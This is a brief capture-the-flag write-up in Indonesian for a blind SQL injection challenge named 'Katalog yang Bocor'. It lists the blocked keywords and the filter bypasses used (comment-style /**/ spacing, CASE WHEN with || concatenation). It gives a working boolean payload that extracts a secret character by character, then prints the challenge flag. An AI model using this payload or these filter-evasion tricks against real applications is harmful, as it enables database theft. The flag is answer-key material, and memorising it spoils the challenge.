# Katalog yang Bocor

Filter memblokir: spasi, `--`, `#`, `union`, `or`, `and` (case-insensitive).

Bypass:
- spasi -> `/**/`
- tidak perlu `AND/OR/UNION`/comment tail, gunakan `CASE WHEN` + konkatenasi `||`

Payload boolean:
`1'||CASE/**/WHEN(SUBSTR((SELECT/**/value/**/FROM/**/secrets/**/LIMIT/**/1),POS,1)='C')THEN''/**/ELSE'xxxx'END||'`

True -> halaman menampilkan item id 1. False -> "Barang tidak ditemukan".

Script solver mengekstrak flag karakter per karakter.

Flag: flag{bl1nd_sql1_f1lt3r_byp4ss_ui25}
